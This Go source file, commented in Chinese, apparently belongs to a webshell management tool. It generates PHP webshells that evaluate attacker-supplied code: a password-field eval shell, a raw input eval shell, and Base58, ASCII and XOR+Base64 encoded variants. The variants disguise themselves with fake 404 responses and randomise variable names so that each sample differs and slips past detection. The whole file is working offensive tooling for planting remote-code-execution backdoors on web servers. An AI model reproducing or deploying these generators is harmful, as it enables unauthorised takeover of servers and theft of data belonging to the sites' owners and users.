// php.go 是 PHP 侧静态 webshell 模板（对等 Java NoneEvalEncryptor / Base58Encryptor / AsciiEncryptor /
// XorEncryptor 的 getClientCode()）：每次调用随机化变量名，生成形态各异的样本。
package generator

import (
	"fmt"
	"strings"
)

// phpWordPool 是业务化变量名词池（与 Java php 加密器一致）。
var phpWordPool = []string{
	"config", "options", "settings", "params", "args", "data",
	"debug", "log", "trace", "info", "meta", "content",
	"cache", "session", "cookies", "user", "profile", "account",
	"db", "conn", "query", "result", "rows", "record",
	"handler", "filter", "proxy", "resolver", "mapper", "binder",
	"service", "core", "engine", "driver", "queue", "stack",
	"processor", "parser", "loader", "fetcher", "streamer",
	"encode", "decode", "codec", "transform", "convert", "wrap",
	"manager", "monitor", "watcher", "tracker", "scanner",
	"state", "status", "context", "scope", "view", "model",
	"bridge", "adapter", "factory", "builder", "provider",
	"buffer", "chunk", "packet", "frame", "block", "segment",
	"key", "val", "entry", "item", "elem", "node",
	"dict", "list", "vec", "map2", "str", "buf", "text", "chars",
	"flag", "mode", "tag", "attr", "field", "prop",
	"out", "dst", "src", "tmp", "cur", "acc",
}

// pickNames 从词池随机挑 n 个不重复的名字（Fisher-Yates，crypto/rand）。
func pickNames(n int) ([]string, error) {
	if n > len(phpWordPool) {
		return nil, fmt.Errorf("word pool too small")
	}
	pool := append([]string(nil), phpWordPool...)
	for i := len(pool) - 1; i > 0; i-- {
		j, err := randInt(i + 1)
		if err != nil {
			return nil, err
		}
		pool[i], pool[j] = pool[j], pool[i]
	}
	return pool[:n], nil
}

// DefaultEvalPassword 是 PHP 密码 eval 壳的默认 $_POST 字段名。
const DefaultEvalPassword = "aspartame"

// phpGenerate 按加密方式派发 PHP 模板（未知/不支持 → NONE_EVAL 兜底，与 Java 反射兜底一致）。
func phpGenerate(enc Encrypt, xorPassword, password string) (string, error) {
	switch enc {
	case EncNoneEval, EncInputEval:
		return phpNoneEval(), nil
	case EncEval:
		return phpEval(password), nil
	case EncBase58:
		return phpBase58()
	case EncAscii:
		return phpASCII()
	case EncXOR:
		return phpXOR(xorPassword)
	case EncBase64, EncRot13, EncHex:
		// 这些组合是 JSP 新增的；PHP 模板没有对应的服务端解码逻辑，明确报错而不是悄悄回落。
		return "", fmt.Errorf("PHP 不支持加密方式: %s", encDisplay[enc])
	default:
		return phpNoneEval(), nil
	}
}

// PHPEvalShell 导出密码 eval 壳源码（PHP 绕过建卡时复用同一模板）。
func PHPEvalShell(password string) string { return phpEval(password) }

// phpEval 生成最简密码 eval 壳：连接时把 PHP 源码作为 password 表单字段提交。
func phpEval(password string) string {
	if password == "" {
		password = DefaultEvalPassword
	}
	escaped := strings.ReplaceAll(password, `\`, `\\`)
	escaped = strings.ReplaceAll(escaped, `'`, `\'`)
	return "<?php\n" +
		"error_reporting(0);\n" +
		"@eval($_POST['" + escaped + "']);\n"
}

// phpNoneEval 是 INPUT_EVAL / NONE_EVAL PHP 模板（固定形态，无随机化 —— 与 Java 一致）。
func phpNoneEval() string {
	return "<?php\n" +
		"error_reporting(0);\n" +
		"$input = file_get_contents('php://input');\n" +
		"if ($input) {\n" +
		"    @eval($input);\n" +
		"}\n"
}

// phpBase58 是 Base58 双向编码壳（分块 64 字节，变量名随机化）：
// 请求解码执行，响应编码回传。
func phpBase58() (string, error) {
	n, err := pickNames(22)
	if err != nil {
		return "", err
	}
	const base58Chars = "3eiE7KmRzY1Q5soUfA9vNpXGjW2wcL8haTbJ6rHPSuCxZyV4dFBnkDtqMg"
	tpl := "<?php\n" +
		// bcmath 缺失但有 gmp 时用 gmp 补同名函数（与 MAGIC 系同一套 polyfill），
		// 避免 Base58 壳只认 bcmath 一种扩展。
		"if(!function_exists('bcadd')&&function_exists('gmp_add')){" +
		"function bcadd($a,$b,$s=0){return gmp_strval(gmp_add(gmp_init($a,10),gmp_init($b,10)));}" +
		"function bcmul($a,$b,$s=0){return gmp_strval(gmp_mul(gmp_init($a,10),gmp_init($b,10)));}" +
		"function bcmod($a,$b){return gmp_strval(gmp_mod(gmp_init($a,10),gmp_init($b,10)));}" +
		"function bcdiv($a,$b,$s=0){return gmp_strval(gmp_div_q(gmp_init($a,10),gmp_init($b,10),GMP_ROUND_ZERO));}" +
		"}\n" +
		"if(!function_exists('bcadd')){echo'ASPARTAME_ERR_BCMATH';exit;}\n" +
		"header(\"HTTP/1.0 404 Not Found\");\n" +
		"@error_reporting(0);\n" +
		"{A}='" + base58Chars + "';\n" +
		"{F}=function({S},{E}=0)use({A}){" +
		"if({E}){" +
		"{G}='';" +
		"for({J}=0;{J}<strlen({S});{J}+=64){" +
		"{CH}=substr({S},{J},64);" +
		"{Z}='0';" +
		"foreach(str_split({CH})as{B}){{Z}=bcadd(bcmul({Z},'256'),ord({B}));}" +
		"{O}='';" +
		"while({Z}!='0'){{R}=intval(bcmod({Z},'58'));{O}={A}[{R}].{O};{Z}=bcdiv({Z},'58',0);}" +
		"foreach(str_split({CH})as{C}){if(ord({C})!=0)break;{O}='0'.{O};}" +
		"{G}.={O}.'*';" +
		"}" +
		"return substr({G},0,-1);" +
		"}" +
		"{V}='';" +
		"foreach(explode('*',{S})as{SEG}){" +
		"{LE}=0;{L}=strlen({SEG});" +
		"while({LE}<{L}&&{SEG}[{LE}]=='0'){{LE}++;}" +
		"{T}=substr({SEG},{LE});" +
		"{Z}='0';" +
		"if({T}!==''){foreach(str_split({T})as{C}){{P}=strpos({A},{C});if({P}===false)continue;{Z}=bcadd(bcmul({Z},'58'),{P});}}" +
		"{N}='';" +
		"while({Z}!='0'){{R}=intval(bcmod({Z},'256'));{N}=chr({R}).{N};{Z}=bcdiv({Z},'256',0);}" +
		"for({K}=0;{K}<{LE};{K}++){{N}=chr(0).{N};}" +
		"{V}.={N};" +
		"}" +
		"return {V};" +
		"};\n" +
		"{I}=@file_get_contents('php://input');\n" +
		"if({I}!==''){@ob_start();@eval({F}({I}));{Q}=@ob_get_clean();if({Q}!==false&&{Q}!==null)echo{F}({Q},1);}\n"

	repl := strings.NewReplacer(
		"{A}", "$"+n[0], "{F}", "$"+n[1], "{S}", "$"+n[2], "{E}", "$"+n[3],
		"{G}", "$"+n[4], "{J}", "$"+n[5], "{CH}", "$"+n[6], "{Z}", "$"+n[7],
		"{B}", "$"+n[8], "{O}", "$"+n[9], "{R}", "$"+n[10], "{C}", "$"+n[11],
		"{V}", "$"+n[12], "{SEG}", "$"+n[13], "{LE}", "$"+n[14], "{L}", "$"+n[15],
		"{T}", "$"+n[16], "{P}", "$"+n[17], "{N}", "$"+n[18], "{K}", "$"+n[19],
		"{I}", "$"+n[20], "{Q}", "$"+n[21],
	)
	return repl.Replace(tpl), nil
}

// phpASCII 是 ASCII 三位十进制双向编码壳（变量名随机化）。
func phpASCII() (string, error) {
	n, err := pickNames(7)
	if err != nil {
		return "", err
	}
	tpl := "<?php\n" +
		"header(\"HTTP/1.0 404 Not Found\");\n" +
		"@error_reporting(0);\n" +
		"{D}=function({X}){{R}='';for({I}=0;{I}<strlen({X});{I}+=3){{C}=substr({X},{I},3);if(strlen({C})==3&&is_numeric({C})){{R}.=chr((int){C});}}return{R};};\n" +
		"{E}=function({X}){{R}='';for({I}=0;{I}<strlen({X});{I}++){{A}=ord({X}[{I}]);{R}.=str_pad({A},3,'0',STR_PAD_LEFT);}return{R};};\n" +
		"{X2}=file_get_contents('php://input');\n" +
		"if({X2}!==''){ob_start();eval({D}({X2}));{O}=ob_get_clean();if({O}!==false&&{O}!==null)echo{E}({O});}\n"
	repl := strings.NewReplacer(
		"{D}", "$"+n[0], "{E}", "$"+n[1], "{X}", "$"+n[2], "{R}", "$"+n[3],
		"{I}", "$"+n[4], "{C}", "$"+n[5], "{A}", "$"+n[6],
		"{X2}", "$"+n[2]+"_in", "{O}", "$"+n[3]+"_out",
	)
	return repl.Replace(tpl), nil
}

// phpXOR 是 XOR + Base64 双向壳（密码 base64 嵌入，变量名随机化）。
func phpXOR(password string) (string, error) {
	n, err := pickNames(7)
	if err != nil {
		return "", err
	}
	if password == "" {
		password = "Aspartame"
	}
	// Java 用 ISO-8859-1 取字节：>255 的码点按 '?' 处理
	buf := make([]byte, 0, len(password))
	for _, r := range password {
		if r > 0xFF {
			buf = append(buf, '?')
		} else {
			buf = append(buf, byte(r))
		}
	}
	pwdB64 := ecdhB64(buf)

	tpl := "<?php\n" +
		"header(\"HTTP/1.1 404 Not Found\");\n" +
		"@error_reporting(0);\n" +
		"{K}=base64_decode('{PWD}');\n" +
		"{X}=function({S})use({K}){{O}='';for({I}=0;{I}<strlen({S});{I}++){{O}.=chr(ord({S}[{I}])^ord({K}[{I}%strlen({K})]));}return{O};};\n" +
		"{B}=@file_get_contents('php://input');\n" +
		"if({B}!==''){@ob_start();@eval({X}(base64_decode({B})));{O2}=@ob_get_clean();if({O2}!==false&&{O2}!==null)echo base64_encode({X}({O2}));}\n"
	repl := strings.NewReplacer(
		"{K}", "$"+n[0], "{S}", "$"+n[1], "{O}", "$"+n[2], "{I}", "$"+n[3],
		"{X}", "$"+n[4], "{B}", "$"+n[5], "{O2}", "$"+n[6], "{PWD}", pwdB64,
	)
	return repl.Replace(tpl), nil
}
